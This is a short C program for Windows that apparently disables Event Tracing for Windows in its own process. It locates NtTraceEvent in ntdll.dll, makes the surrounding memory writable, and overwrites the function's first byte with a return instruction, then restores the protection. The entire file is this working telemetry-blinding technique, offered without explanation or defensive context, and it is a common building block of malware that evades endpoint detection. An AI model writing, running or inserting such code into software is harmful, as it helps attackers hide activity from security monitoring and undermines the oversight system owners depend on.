#include <windows.h>
#include <stdint.h>

int main(void) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) {
        return 1;
    }

    FARPROC pNtTraceEvent = GetProcAddress(ntdll, "NtTraceEvent");
    if (!pNtTraceEvent) {
        return 1;
    }

    BYTE *target = (BYTE *)pNtTraceEvent;
    LPVOID region = (LPVOID)(target - 0x100);
    SIZE_T size = 0x101;
    DWORD oldProtect = 0;

    if (!VirtualProtect(region, size, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        return 1;
    }

    *target = 0xC3;

    VirtualProtect(region, size, oldProtect, &oldProtect);
    return 0;
}
